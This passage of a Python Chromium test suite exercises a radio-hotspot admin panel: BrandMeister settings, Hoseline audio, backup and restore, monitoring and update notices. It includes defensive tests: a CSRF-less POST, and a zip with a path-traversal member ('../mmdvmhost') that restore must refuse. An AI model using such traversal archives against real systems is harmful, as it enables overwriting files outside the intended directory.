    check_post("remove", network(), "bm/subscription", {"peer": BM_PEER, "slot": 0, "group": 2341, "action": "delete"})
    equal("remove: subscriptions", statics(), [["0", "91", "World-wide"]])
    before = len(requests())
    v.command("/refresh", {})
    wait("reloaded page", lambda: text("bm-peer-id") == str(BM_PEER), timeout=15)
    idle()
    equal("reload after remove repeats nothing", since(before), [profile])
    equal("reload after remove: browser POSTs", network(), [])
    # 7. a POST without the CSRF header is refused before BrandMeister
    before = len(requests())
    status = v.command("/execute/async", {"script": """const done = arguments[0];
      fetch('/manage/api/bm/subscription', {method: 'POST', headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({peer: %d, slot: 0, group: 2341, action: 'add'})}).then(r => done(r.status))""" % BM_PEER, "args": []})
    equal("no CSRF status", status, 403)
    equal("no CSRF: API requests", since(before), [])
    network()
    equal("subscriptions keep radio files", stand.pair(), original)
    equal("subscriptions restart nothing", stand.restarts(), history)
    # 8. the master: search by country, Cancel writes nothing, OK saves DMRGateway through Configuration
    v.type_into('input[aria-label="Find master"]', "germany")
    wait("master search", lambda: v.js("return document.querySelector('select[aria-label=\"BrandMeister master\"]').value").endswith(",BM_2621_Germany"))
    v.js("window.confirm = () => false")
    v.click('input[value="Save Master"]')
    equal("cancelled master: browser POSTs", network(), [])
    same_pair("cancelled master", stand.pair(), original)
    v.js("window.confirm = m => { window.qaConfirm = m; return true; }")
    v.click('input[value="Save Master"]')
    wait("master saved", lambda: notice("status") == "BrandMeister master saved: BM 2621 Germany.", timeout=30)
    idle()
    equal("master confirmation", v.js("return window.qaConfirm"),
          "Change the BrandMeister master to 2621 Germany (192.0.2.62)? DMRGateway settings are changed and the radio services restart.")
    posts = network()
    equal("master POST", [(p["url"].split("/manage/api/")[1], json.loads(p["postData"])["form"]) for p in posts],
          [("configure", {"dmrMasterHost1": "192.0.2.62,passw0rd,62031,BM_2621_Germany"})])
    gw2 = gw.replace(b"\nAddress=192.0.2.41\n", b"\nAddress=192.0.2.62\n").replace(b"\nName=GoDMRServer\n", b"\nName=BM_2621_Germany\n")
    assert gw2.count(b"BM_2621_Germany") == 1 and b"192.0.2.62" in gw2, "fixture lines"
    same_pair("master save", stand.pair(), (host, gw2))
    history += ["dmrgateway.service ok", "mmdvmhost.service ok"]
    equal("master restarts", stand.restarts(), history)
    equal("master shown", text("bm-peer-master"), "BM 2621 Germany")
    equal("same peer after the master change", text("bm-peer-id"), str(BM_PEER))
    # 9. the key never left the board
    no_secret("BrandMeister page")
    stand.exec("rm", "-f", marker, "/etc/bmapi.key", BM_EXPECT, f"{hosts}/DMR_Hosts.txt", f"{hosts}/TGList_BM.txt")
    print("PASS Chromium BrandMeister: the admin menu opens #brandmeister with peer 234123401 (simplex, slot 0), master "
          "BM 2341 United Kingdom and the public profile (static 0/91, dynamic 0/9990) read without Authorization; Add "
          "without a key shows 'Save a BrandMeister API key first.' and reaches nothing; a wrong key is saved 0600 through "
          "keys-write and BrandMeister's 401 is shown; HTTP 503 is shown; each refusal leaves the subscriptions; TG 2341 "
          "found by name is added (one POST with the key, slot 0, then a profile re-read) and the same subscription "
          "removed (one DELETE); reloads repeat nothing; every POST carried the CSRF header, one without it is 403; the "
          "master search 'germany' and confirm() save only dmrMasterHost1, changing exactly DMRGateway Address and Name "
          "with one radio restart; the key is absent from the page, network bodies and logs", flush=True)


HOSELINE_LOG = "/run/gospot-qa/hoseline-events"
HOSELINE_SOURCE = 2340001  # fake_hoseline.py --source


def exercise_hoseline(v, stand, origin, original):
    """BrandMeister Hoseline player under Local RF Activity, against fake_hoseline.py run by run.sh --hoseline."""
    history = stand.restarts()
    conf = stand_settings(stand)
    groups = [int(g) for g in conf["HOSELINE_TALKGROUPS"].split(",")]
    limit = int(conf["HOSELINE_MAX_LISTENERS"])
    socket_url = "wss" + origin[len("https"):] + "/manage/api/hoseline?tg="

    def log():
        data = stand.read(HOSELINE_LOG).decode() if stand.exists(HOSELINE_LOG) else ""
        return [json.loads(line) for line in data.splitlines()]

    def spotter(kind, after=0):
        return [e for e in log()[after:] if e["event"] == kind]

    def status():
        return v.js("return document.getElementById('hoselineStatus')?.innerText.trim() ?? null")

    def sockets(events, url):
        created = {e["params"]["requestId"] for e in events
                   if e["method"] == "Network.webSocketCreated" and e["params"]["url"] == url}
        frames = [e["params"]["response"] for e in events
                  if e["method"] == "Network.webSocketFrameReceived" and e["params"]["requestId"] in created]
        closed = [e for e in events if e["method"] == "Network.webSocketClosed" and e["params"]["requestId"] in created]
        return created, frames, closed

    def no_console_errors(stage, refused=False):
        # A refused handshake (the limit check) is logged by Chromium itself.
        for entry in v.command("/se/log", {"type": "browser"}):
            text = entry.get("message", "")
            if ("Content Security Policy" in text or "Uncaught" in text
                    or ("hoseline" in text.lower() and not (refused and "503" in text))):
                raise AssertionError(f"{stage}: browser console: {text}")

    v.events()
    v.command("/url", {"url": origin + "/manage/#power"})
    v.command("/url", {"url": origin + "/manage/"})
    # 1. the player sits under Local RF Activity and offers the configured talkgroups
    wait("Hoseline talkgroups", lambda: v.js("return document.querySelectorAll('select[name=hoselineTalkgroup] option').length") > 0,
         timeout=15)
    equal("Hoseline placement", v.js("const h = document.querySelector('#localTxs ~ #hoseline');"
                                     "return h ? h.querySelector('b').innerText.trim() : null"), "BrandMeister Hoseline")
    equal("offered talkgroups", v.js("return [...document.querySelectorAll('select[name=hoselineTalkgroup] option')].map(o => o.value)"),
          [str(g) for g in sorted(set(groups))])
    equal("default talkgroup", v.js("return document.querySelector('select[name=hoselineTalkgroup]').value"), "91")
    equal("idle status", status(), "Stopped")
    equal("no relay before Play", spotter("open"), [])
    # 2. Play (a real click: the AudioContext needs a user gesture) opens one relay for the selected TG
    tg = groups[1] if len(groups) > 1 else groups[0]
    v.js("const s = document.querySelector('select[name=hoselineTalkgroup]'); s.value = arguments[0];"
         "s.dispatchEvent(new Event('change', {bubbles: true}))", str(tg))
    before = len(log())
    v.click('input[name="hoselinePlay"]')
    try:
        wait("listening status", lambda: (status() or "").startswith(f"Listening to TG {tg}"), timeout=30)
    except AssertionError:
        print("DEBUG hoseline status:", repr(status()), "spotter log:", log()[-4:], flush=True)
        for e in v.events():
            if "webSocket" in e["method"] or "hoseline" in json.dumps(e)[:400]:
                print("DEBUG event:", json.dumps(e)[:400], flush=True)
        for entry in v.command("/se/log", {"type": "browser"}):
            print("DEBUG console:", entry.get("message", "")[:300], flush=True)
        raise
    wait("caller shown", lambda: status() == f"Listening to TG {tg}: {HOSELINE_SOURCE}", timeout=10)
    equal("caller link", v.js("return document.querySelector('#hoselineStatus a')?.href"),
          f"https://database.radioid.net/database/view?id={HOSELINE_SOURCE}")
    opened = spotter("open", before)
    equal("one upstream connection", [(e["token"], e["origin"], e["spotter"]) for e in opened],
          [(True, "https://" + urlsplit(conf["HOSELINE_PAGE_URL"]).netloc, True)])
    equal("subscription", [(e["id"], e["tg"]) for e in spotter("subscribe", before)], [(opened[0]["id"], tg)])
    # 3. μ-law audio reaches the browser as binary WebSocket frames
    wait("audio frames", lambda: spotter("call", before), timeout=10)
    events = v.events()
    created, frames, _ = sockets(events, socket_url + str(tg))
    equal("browser sockets for the TG", len(created), 1)
    audio = [f for f in frames if f["opcode"] == 2]
    texts = [json.loads(f["payloadData"]) for f in frames if f["opcode"] == 1]
    if len(audio) < 10 or any(len(base64.b64decode(f["payloadData"])) != 480 for f in audio):
        raise AssertionError(f"audio frames: {len(audio)} {[len(base64.b64decode(f['payloadData'])) for f in audio][:5]}")
    equal("first relay events", texts[:2], [{"type": "listening", "tg": tg}, {"type": "start", "source": HOSELINE_SOURCE}])
    if {"type": "end"} not in texts:
        raise AssertionError(f"no call end event: {texts}")
    equal("playback", "unavailable" in status(), False)
    no_console_errors("playing")
    # 4. Stop closes the browser socket and the relay closes its upstream connection
    v.click('input[name="hoselineStop"]')
    wait("stopped status", lambda: status() == "Stopped")
    wait("upstream closed", lambda: [e["id"] for e in spotter("close", before)] == [opened[0]["id"]], timeout=10)
    wait("browser socket closed", lambda: sockets(events + v.events(), socket_url + str(tg))[2])
    # 5. with HOSELINE_MAX_LISTENERS other listeners, Play reports the limit and opens no relay
    before = len(log())
    v.js("window.qaHoseline = Array.from({length: arguments[1]}, () => new WebSocket(arguments[0]))",
         socket_url + str(groups[0]), limit)
    wait(f"{limit} listeners", lambda: len(spotter("subscribe", before)) == limit, timeout=10)
    v.click('input[name="hoselinePlay"]')
    wait("limit error", lambda: status() == f"Too many listeners: all {limit} Hoseline slots are in use. Try again later.",
         timeout=10)
    equal("no extra upstream connection", len(spotter("open", before)), limit)
    v.js("window.qaHoseline.forEach(s => s.close())")
    wait("listeners closed", lambda: len(spotter("close", before)) == limit, timeout=10)
    no_console_errors("limit", refused=True)
    # 6. without AudioWorklet (the operator page over plain HTTP is not a secure
    #    context) the player schedules buffer sources instead of failing
    v.js("""Object.defineProperty(BaseAudioContext.prototype, 'audioWorklet', {get: () => undefined, configurable: true});
            window.qaSources = 0; const orig = BaseAudioContext.prototype.createBufferSource;
            BaseAudioContext.prototype.createBufferSource = function () { window.qaSources++; return orig.call(this); };""")
    v.click('input[name="hoselinePlay"]')
    wait("fallback plays audio", lambda: v.js("return window.qaSources") > 0, timeout=15)
    if "unavailable" in status():
        raise AssertionError("fallback reported: " + status())
    v.click('input[name="hoselineStop"]')
    wait("fallback stopped", lambda: status() == "Stopped")
    # 7. with TGList_BM.txt in the host files every BrandMeister talkgroup is
    #    offered after the favourites, found by number or name, and playable
    hosts = conf["GOSPOT_HOSTS_DIR"]
    stand.exec("sh", "-c", f"mkdir -p {hosts} && printf '%s\\n' '91;0;Worldwide;TG91' '2340;0;UK Wide;TG2340' "
               f"'25501;0;Ukraine Kyiv;TG25501' '3100;0;USA Nationwide Very Long Talkgroup Name;TG3100' "
               f"> {hosts}/TGList_BM.txt")
    v.command("/url", {"url": origin + "/manage/#power"})
    v.command("/url", {"url": origin + "/manage/"})
    wait("catalog offered", lambda: v.js("return [...document.querySelectorAll('select[name=hoselineTalkgroup] optgroup')]"
                                         ".map(g => g.label)") == ["Favourites", "All BrandMeister talkgroups"], timeout=15)
    equal("favourites", v.js("return [...document.querySelectorAll('optgroup[label=Favourites] option')].map(o => o.value)"),
          [str(g) for g in sorted(set(groups))])
    equal("catalog without the favourites", v.js("return [...document.querySelectorAll('select[name=hoselineTalkgroup] "
                                                 "optgroup:last-child option')].map(o => o.textContent)"),
          [t for t in ["TG 2340 UK Wide", "TG 3100 USA Nationwide Very Long Talkgroup Name",
                       "TG 25501 Ukraine Kyiv"] if int(t.split()[1]) not in groups])
    # Long names stay inside the Talkgroup column: nothing overflows the
    # table, and Action and Status keep their share of the width.
    layout = v.js("const t = document.querySelector('#hoseline table'); const c = t.rows[0].cells;"
                  "const sel = document.querySelector('select[name=hoselineTalkgroup]').getBoundingClientRect();"
                  "return {overflow: t.scrollWidth - t.clientWidth, table: t.clientWidth, cols: [...c].map(x => x.offsetWidth),"
                  " selectRight: sel.right, talkgroupRight: c[0].getBoundingClientRect().right}")
    if (layout["overflow"] > 1 or layout["selectRight"] > layout["talkgroupRight"] + 1
            or min(layout["cols"][1:]) < 0.15 * layout["table"]):
        raise AssertionError(f"Hoseline layout: {layout}")
    v.js("const f = document.querySelector('input[name=hoselineFind]'); f.value = 'ukraine kyiv';"
         "f.dispatchEvent(new Event('input', {bubbles: true}))")
    try:
        wait("search narrows the list", lambda: v.js("return document.querySelector('select[name=hoselineTalkgroup]').value") == "25501")
    except AssertionError:
        print("DEBUG search:", v.js("const s = document.querySelector('select[name=hoselineTalkgroup]');"
                                    "return [s.value, document.querySelector('input[name=hoselineFind]').value,"
                                    " [...s.querySelectorAll('optgroup')].map(g => g.label + ':' + [...g.children].map(o => o.value).join(','))]"), flush=True)
        raise
    equal("search result label", v.js("return document.querySelector('select[name=hoselineTalkgroup] optgroup:last-child').label"),
          "BrandMeister: 1 found")
    before = len(log())
    v.click('input[name="hoselinePlay"]')
    wait("catalog talkgroup plays", lambda: (status() or "").startswith("Listening to TG 25501"), timeout=30)
    equal("catalog subscription", [e["tg"] for e in spotter("subscribe", before)], [25501])
    v.click('input[name="hoselineStop"]')
    wait("catalog stopped", lambda: status() == "Stopped")
    stand.exec("rm", "-f", f"{hosts}/TGList_BM.txt")
    no_console_errors("catalog")
    same_pair("Hoseline leaves radio files", stand.pair(), original)
    equal("Hoseline restarts", stand.restarts(), history)
    print("PASS Chromium Hoseline: table under Local RF Activity lists HOSELINE_TALKGROUPS (TG91 default); Play opens "
          f"one relay for TG{tg} (spotter saw the page token, Origin and the spotter subprotocol, then [1,[{tg}]]); "
          f"480-byte μ-law frames and start/end events arrive, the status links caller {HOSELINE_SOURCE}; Stop closes "
          f"the upstream; with {limit} listeners open Play shows the limit error without a new relay; without AudioWorklet "
          "(plain HTTP) audio plays through scheduled buffer sources; with TGList_BM.txt the BrandMeister talkgroups follow "
          "the favourites, a name search selects TG25501 and Play subscribes to it; no CSP errors; "
          "radio files and services untouched", flush=True)


def exercise_backup(v, stand, origin, folder, original):
    """Classic Backup/Restore through Chromium against the real helper."""
    import base64
    import io
    host, gw = original
    v.command("/url", {"url": origin + "/manage/#backup"})
    wait("backup page did not load", lambda: v.js("return !!document.querySelector('input[type=file]')"))
    blob = v.command('/execute/async', {'script': """fetch('/manage/api/backup/classic').then(async r => {
        const b = new Uint8Array(await r.arrayBuffer()); let s=''; for (const x of b) s += String.fromCharCode(x);
        arguments[arguments.length-1]([r.status, r.headers.get('content-disposition'), btoa(s)]); })""", 'args': []})
    equal("backup status", blob[0], 200)
    assert re.search(r'filename="GoSpot_Config_[^"]+_\d{4}-[A-Z][a-z]{2}-\d{2}\.zip"', blob[1]), blob[1]
    archive = base64.b64decode(blob[2])
    with ZipFile(io.BytesIO(archive)) as z:
        names = set(z.namelist())
        equal("backup mmdvmhost", z.read("mmdvmhost"), host)
        equal("backup dmrgateway", z.read("dmrgateway"), gw)
    assert not any(n.endswith(".php") for n in names), names
    history = stand.restarts()
    # change both files, then restore the archive through the page
    stand.exec("sed", "-i", "s/^Callsign=DEMO1$/Callsign=CHANGED/", "/etc/MMDVM-Host.ini")
    stand.exec("sed", "-i", "s/^Address=192.0.2.11$/Address=192.0.2.99/", "/etc/DMRGateway.ini")
    assert stand.pair() != original
    path = folder / "restore.zip"
    path.write_bytes(archive)
    v.choose_file("input[type=file]", path)
    v.js("window.confirm = () => true")
    v.click("button.icon")
    wait("restore did not finish", lambda: v.js("return document.body.innerText.includes('Configuration restored.')"))
    same_pair("restored files", stand.pair(), original)
    # SEC-01: Restore writes the radio configurations root:RADIO_CONFIG_GROUP RADIO_CONFIG_MODE (classic Pi-Star wrote 0644).
    stand.check_private("restore")
    history += ["dmrgateway.service ok", "mmdvmhost.service ok"]
    equal("restore restarts", stand.restarts(), history)
    # a classic Pi-Star archive: its pistar-css.ini member lands in the GoSpot CSS file
    css, theme = "/etc/gospot-css.ini", b"[Background]\nPage=123456\n"
    css_before = stand.read(css) if stand.exists(css) else None
    classic = io.BytesIO()
    with ZipFile(classic, "w") as z:
        z.writestr("mmdvmhost", host)
        z.writestr("pistar-css.ini", theme)
    path = folder / "Pi-Star_Config_gospot3_2026-Nov-27.zip"
    path.write_bytes(classic.getvalue())
    v.command("/url", {"url": origin + "/manage/#expert"})
    v.command("/url", {"url": origin + "/manage/#backup"})
    wait("backup page did not reload", lambda: v.js("return !!document.querySelector('input[type=file]')"))
    v.choose_file("input[type=file]", path)
    v.js("window.confirm = () => true")
    v.click("button.icon")
    wait("classic restore did not finish", lambda: v.js("return document.body.innerText.includes('Configuration restored.')"))
    equal("classic member installed as gospot-css.ini", stand.read(css), theme)
    assert not stand.exists("/etc/pistar-css.ini"), "classic member name written"
    same_pair("classic restore radio files", stand.pair(), original)
    history += ["dmrgateway.service ok", "mmdvmhost.service ok"]
    equal("classic restore restarts", stand.restarts(), history)
    if css_before is None:
        stand.exec("rm", "-f", css)
    path = folder / "restore.zip"
    # an unsafe archive is refused without touching anything
    bad = io.BytesIO()
    with ZipFile(bad, "w") as z:
        z.writestr("../mmdvmhost", "[General]\nCallsign=EVIL\n")
    path.write_bytes(bad.getvalue())
    v.command("/url", {"url": origin + "/manage/#expert"})
    v.command("/url", {"url": origin + "/manage/#backup"})
    wait("backup page did not reload", lambda: v.js("return !!document.querySelector('input[type=file]')"))
    v.choose_file("input[type=file]", path)
    v.js("window.confirm = () => true")
    v.click("button.icon")
    wait("unsafe archive not refused", lambda: v.js("return document.body.innerText.includes('has an unsafe name')"))
    same_pair("refused archive", stand.pair(), original)
    equal("refused archive restarts", stand.restarts(), history)
    print("PASS Chromium Backup/Restore: classic zip download (GoSpot_Config_<host>_<Y-M-d>.zip, classic member names, "
          f"exact file bytes, no PHP), restore of changed files back to the archive, {RADIO_PERM} (SEC-01), DMRGateway then "
          "MMDVMHost restarted, a classic Pi-Star_Config zip restores pistar-css.ini as /etc/gospot-css.ini, "
          "unsafe archive refused without writes or restarts", flush=True)

DSTAR_FIXTURES = Path(__file__).resolve().parents[2] / "panel/testdata/dstar"
DSTAR_CALLS = "/run/gospot-qa/remotecontrold-calls"
DSTAR_PASSWORD = "rc-Secret-7"  # remotePassword of the ircddbgateway fixture
DSTAR_ACCEPTED = "remotecontrold: command accepted by the gateway/starnetserver"


MONITOR_RESTARTS = "/run/gospot-qa/monitor-restarts"
# GET from the status panel inside the stand (it listens on PANEL_PORT there).
PANEL_GET = """import sys, urllib.error, urllib.request
opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
try:
    r = opener.open(sys.argv[1], timeout=5)
    code, body = r.status, r.read()
except urllib.error.HTTPError as e:
    code, body = e.code, e.read()
sys.stdout.buffer.write(str(code).encode() + b"\\n" + body)
"""
NETWORK_STATE = {"off": 0, "on": 1, "warn": 2, "fail": 3}


def panel_get(stand, path):
    port = stand_settings(stand)["PANEL_PORT"]
    out = stand.exec("python3", "-I", "-c", PANEL_GET, f"http://127.0.0.1:{port}{path}").stdout
    code, _, body = out.partition(b"\n")
    return int(code), body


def scrape_metrics(stand):
    """The panel's /metrics as {series: value}; the series keep the labels as served."""
    code, body = panel_get(stand, "/metrics")
    equal("/metrics status", code, 200)
    series = {}
    for line in body.decode().splitlines():
        if line and not line.startswith("#"):
            name, value = line.rsplit(" ", 1)
            series[name] = float(value)
    return series


def metrics_agree(stand, monitor, ysf_state, down, restarts):
    """/metrics agrees with the panel's /api/dashboard and /manage/api/monitor,
    and YSF is as expected; returns a description, or None to retry."""
    m = scrape_metrics(stand)
    code, body = panel_get(stand, "/api/dashboard")
    equal("/api/dashboard status", code, 200)
    networks = json.loads(body)["Networks"]
    for cell in networks:
        mode = cell["label"].removesuffix(" Net")
        if m.get(f'gospot_network_state{{mode="{mode}"}}') != NETWORK_STATE[cell["state"]]:
            return None
    for mode in monitor["modes"]:
        if (m.get(f'gospot_monitor_down{{mode="{mode["mode"]}"}}') != float(mode["down"])
                or m.get(f'gospot_monitor_restarts{{mode="{mode["mode"]}"}}') != mode["restarts"]):
            return None
    ysf = (m.get('gospot_network_state{mode="YSF"}'), m.get('gospot_monitor_down{mode="YSF"}'),
           m.get('gospot_monitor_restarts{mode="YSF"}'), m.get('gospot_unit_restarts_total{unit="ysfgateway.service"}'),
           m.get('gospot_unit_active{unit="mmdvmhost.service"}'), m.get('gospot_monitor_active'))
    if ysf != (NETWORK_STATE[ysf_state], float(down), restarts, restarts, 1, 1):
        return None
    return f"YSF network_state={ysf[0]:g} monitor_down={ysf[1]:g} monitor_restarts={ysf[2]:g} unit_restarts_total={ysf[3]:g}"
MONITOR_REVIVE = "/run/gospot-qa/ysf-revive"


def exercise_monitor(v, stand, origin, original):
    """MON-01 network status monitor, run by run.sh --monitor: YSF enabled with a
    YSFGateway stand-in, MONITOR_INTERVAL=2, MONITOR_FAIL_AFTER=2,
    MONITOR_START_GRACE=4, MONITOR_MODES=YSF."""
    history = stand.restarts()
    conf = stand_settings(stand)
    interval, fail_after, grace = (int(conf[k]) for k in ("MONITOR_INTERVAL", "MONITOR_FAIL_AFTER", "MONITOR_START_GRACE"))
    detect = interval * fail_after + grace + 10  # generous: one restart cycle

    def state():
        return v.js("return fetch('/manage/api/monitor', {cache: 'no-store'}).then(r => r.json())")

    def ysf():
        return next((m for m in state()["modes"] if m["mode"] == "YSF"), {})

    def restarts():
        return stand.read(MONITOR_RESTARTS).decode().splitlines() if stand.exists(MONITOR_RESTARTS) else []

    def alerts():
        return v.js("return [...document.querySelectorAll('.monitor-alert')].map(e => e.innerText.trim())")

    v.command("/url", {"url": origin + "/manage/"})
    # 1. the monitor runs, sees YSF green and watches nothing else
    try:
        wait("monitor sees YSF on", lambda: ysf().get("state") == "on" and not state().get("paused"), timeout=detect)
    except AssertionError:
        print("DEBUG monitor:", json.dumps(state())[:1500], flush=True)
        print("DEBUG procs:", stand.exec("sh", "-c", "cat /proc/[0-9]*/comm | sort | uniq -c").stdout.decode(), flush=True)
        raise
    st = state()
    equal("monitor action", (st["enabled"], st["action"], st["interval"]), (True, "restart", interval))
    equal("only YSF watched", sorted(m["mode"] for m in st["modes"] if m["state"] != "off"), ["YSF"])
    equal("no alert while green", alerts(), [])
    agreed = [wait("/metrics agrees while YSF is green", lambda: metrics_agree(stand, state(), "on", False, 0), timeout=15)]
    # 2. YSFGateway dies: after MONITOR_FAIL_AFTER red checks it is restarted once
    stand.exec("sh", "-c", 'for p in /proc/[0-9]*; do [ "$(cat "$p/comm" 2>/dev/null)" = YSFGateway ] && kill "${p#/proc/}"; done; true')
    wait("restart requested", lambda: restarts() == ["ysfgateway.service"], timeout=detect)
    y = ysf()
    equal("YSF down after the restart", (y["state"], y["down"], y["restarts"], y["lastAction"], y["process"]),
          ("fail", True, 1, "restarted YSFGateway", "YSFGateway"))
    agreed.append(wait("/metrics agrees while YSF is down", lambda: metrics_agree(stand, state(), "fail", True, 1), timeout=15))
    # 3. the page shows it above Network Status while it stays down
    wait("alert on the admin page", lambda: any(re.fullmatch(r"YSF Net down since \d\d:\d\d, restarted 1×", a) for a in alerts()),
         timeout=15)
    # 4. the next restart brings it back: the alert goes and the mode is green
    stand.exec("touch", MONITOR_REVIVE)
    wait("second restart", lambda: restarts() == ["ysfgateway.service"] * 2, timeout=detect)
    wait("YSF up again", lambda: ysf().get("state") == "on" and not ysf().get("down"), timeout=detect)
    wait("alert gone", lambda: alerts() == [], timeout=15)
    agreed.append(wait("/metrics agrees when YSF is back", lambda: metrics_agree(stand, state(), "on", False, 2), timeout=15))
    log = stand.read("/tmp/gospot-wizard.log").decode()
    for line in ("monitor: YSF Net down since", "monitor: YSF Net: restarted YSFGateway (1 in the last 1h0m0s)",
                 "monitor: YSF Net: restarted YSFGateway (2 in the last 1h0m0s)", "monitor: YSF Net is up again"):
        if line not in log:
            raise AssertionError(f"wizard log lacks {line!r}:\n{log[-2000:]}")
    # 5. nothing else was touched
    same_pair("monitor leaves radio files", stand.pair(), original)
    equal("monitor radio restarts", stand.restarts(), history)
    print("PASS Chromium monitor: with MONITOR_MODES=YSF the monitor watches YSF only and shows it green; when YSFGateway "
          f"dies it is restarted through sudo gospot-monitor after {fail_after} red checks ({interval} s apart), the API "
          "reports YSF down with 1 restart and the admin page shows \"YSF Net down since HH:MM, restarted 1×\" above "
          "Network Status; the next restart brings it back, the alert disappears, the wizard log records down / restarted / "
          "up again; radio files and the DMR/MMDVMHost units untouched", flush=True)
    print("PASS /metrics (METRICS_ENABLE=1): every gospot_network_state equals the panel's /api/dashboard Network Status "
          "cell and gospot_monitor_down/restarts equal /manage/api/monitor at each step: " + "; ".join(agreed), flush=True)


def exercise_update(v, stand, origin, original):
    """Update notice, run by run.sh --update: fake_repo.py serves a GoSpot apt
    repository signed with a throw-away key (gospot 0.12.9-1, gospot-radio
    0.12.8-1); the fixture dpkg status has both at 0.12.8-1."""
    history = stand.restarts()
    status_file = stand_settings(stand)["DPKG_STATUS_FILE"]

    def notice():
        return v.js("const a = document.querySelector('[data-testid=\"update-notice\"]');"
                    "return a ? [a.innerText.trim(), a.getAttribute('href')] : null")

    def requests():
        if not stand.exists("/run/gospot-qa/repo-requests"):
            return []
        return [json.loads(line) for line in stand.read("/run/gospot-qa/repo-requests").decode().splitlines()]

    def panel_update():
        code, body = panel_get(stand, "/api/dashboard")
        equal("/api/dashboard status", code, 200)
        return json.loads(body).get("Update")

    # 1. the admin dashboard: the first page load starts the check, the notice follows
    v.command("/url", {"url": origin + "/manage/"})
    try:
        wait("notice on the admin dashboard", lambda: notice() == ["Update available: 0.12.9-1", "/manage/#update"], timeout=20)
    except AssertionError:
        print("DEBUG repository requests:", requests(), flush=True)
        print("DEBUG panel log:", stand.read("/tmp/gospot-panel.log").decode()[-1500:], flush=True)
        raise
    equal("/api/dashboard Update", panel_update(), {"Version": "0.12.9-1", "Packages": [
        {"Name": "gospot", "Installed": "0.12.8-1", "Available": "0.12.9-1", "Newer": True},
        {"Name": "gospot-radio", "Installed": "0.12.8-1", "Available": "0.12.8-1", "Newer": False}]})
    # 2. the other admin pages show it in their header too
    v.command("/url", {"url": origin + "/manage/#power"})
    wait("notice on the Power page", lambda: notice() == ["Update available: 0.12.9-1", "/manage/#update"], timeout=15)
    # 3. the Update page lists installed and available versions, without the header notice
    v.command("/url", {"url": origin + "/manage/#update"})
    rows = lambda: v.js("const t = document.querySelector('[data-testid=\"update-versions\"]');"
                        "return t ? [...t.querySelectorAll('tr')].map(r => [...r.children].map(c => c.innerText.trim())) : null")
    wait("versions on the Update page", lambda: rows() == [["GoSpot update available: 0.12.9-1"], ["Package", "Installed", "Available"],
                                                         ["gospot", "0.12.8-1", "0.12.9-1 (newer)"],
                                                         ["gospot-radio", "0.12.8-1", "0.12.8-1"]], timeout=15)
    equal("no header notice on the Update page", notice(), None)
    shots = os.environ.get("UPDATE_SCREENSHOTS")
    if shots:
        for fname, url, (width, height, mobile) in (("update-notice", "/manage/", (1280, 900, False)),
                                                    ("update-notice-mobile", "/manage/", (390, 844, True)),
                                                    ("update-page", "/manage/#update", (1280, 900, False))):
            v.cdp("Emulation.setDeviceMetricsOverride", {"width": width, "height": height, "deviceScaleFactor": 1, "mobile": mobile})
            v.command("/url", {"url": origin + url})
            time.sleep(2)
            data = v.cdp("Page.captureScreenshot", {"format": "png", "clip": {"x": 0, "y": 0, "width": width, "height": 420, "scale": 1}})["data"]
            Path(shots, fname + ".png").write_bytes(base64.b64decode(data))
            print(f"saved {shots}/{fname}.png", flush=True)
        v.cdp("Emulation.setDeviceMetricsOverride", {"width": 1280, "height": 900, "deviceScaleFactor": 1, "mobile": False})
        wide = v.js("return document.documentElement.scrollWidth <= 1280")
        equal("no horizontal scroll", wide, True)
    # 4. one check for all those page loads, with the generic User-Agent only
    got = requests()
    equal("repository requests", [r["path"] for r in got],
          ["/gospot-repo/dists/bookworm/InRelease", "/gospot-repo/dists/bookworm/main/binary-armhf/Packages"])
    equal("User-Agent", {r["agent"] for r in got}, {"GoSpot-update-check"})
    # 5. after the upgrade (dpkg status) the notice goes without a new download
    stand.exec("sh", "-c", 'sed -i "s/^Version: 0.12.8-1$/Version: 0.12.9-1/" "$1"', "sh", status_file)
    v.command("/url", {"url": origin + "/manage/"})
    wait("notice gone after the upgrade", lambda: v.js("return !!document.querySelector('.container h1')") and notice() is None
         and (panel_update() or {}).get("Version") is None, timeout=15)
    equal("no new repository request", len(requests()), 2)
    log = stand.read("/tmp/gospot-panel.log").decode()
    if "update check:" in log:
        raise AssertionError(f"panel logged an update check error:\n{log[-1500:]}")
    same_pair("update notice leaves radio files", stand.pair(), original)
    equal("update notice radio restarts", stand.restarts(), history)
    print("PASS Chromium update notice: the first admin page load made the status panel fetch the fixture repository's "
          "InRelease (gpgv against the source's Signed-By keyring) and Packages (SHA256 from InRelease) once, with "
          "User-Agent GoSpot-update-check; /manage/ and the Power page header show \"Update available: 0.12.9-1\" linking "
          "/manage/#update; the Update page lists gospot 0.12.8-1 -> 0.12.9-1 (newer) and gospot-radio 0.12.8-1 = 0.12.8-1 "
          "without the header notice; after the dpkg status shows 0.12.9-1 the notice and /api/dashboard Update.Version "
          "are gone with no new request; no check error logged; radio files and units untouched", flush=True)


def exercise_dstar(v, stand, origin, original):
    """D-Star panels (dstarrepeater/*.php) for both controllers and the D-Star Link
    Manager, with classic fixture logs and a fake remotecontrold at GOSPOT_BIN_DIR."""
    conf = stand_settings(stand)
    host_ini = conf["CONF_MMDVMHOST"]
    logs, hosts = conf["GOSPOT_LOG_DIR"], conf["GOSPOT_HOSTS_DIR"]
    markers = conf["MARKER_MMDVMHOST"], conf["MARKER_DSTARREPEATER"]
    history = stand.restarts()
    seen = []

    def put(path, data, mode="644"):
        stand.exec("sh", "-c", 'mkdir -p "$(dirname "$1")" && printf "%s" "$2" >"$1" && chown root:root "$1" && chmod "$3" "$1"',
                   "sh", path, data, mode)

    for name in ("Links.log", "Headers.log", "STARnet.log"):
        put(f"{logs}/{name}", (DSTAR_FIXTURES / name).read_text())
    for name in ("DCS_Hosts.txt", "DPlus_Hosts.txt", "DExtra_Hosts.txt"):
        put(f"{hosts}/{name}", (DSTAR_FIXTURES / name).read_text())
    put(conf["CONF_IRCDDBGATEWAY"], (DSTAR_FIXTURES / "ircddbgateway").read_text())
    install_fake(stand, FAKES / "fake-remotecontrold", conf["GOSPOT_BIN_DIR"] + "/remotecontrold")
    stand.exec("sh", "-c", 'rm -f "$1" && touch "$1" && chown gospot-wizard:gospot-wizard "$1"', "sh", DSTAR_CALLS)
    # MMDVMHost with D-Star and the D-Star network; the panels read the INI as gospot-wizard
    # through RADIO_CONFIG_GROUP (SEC-01): the fixture stays closed to others.
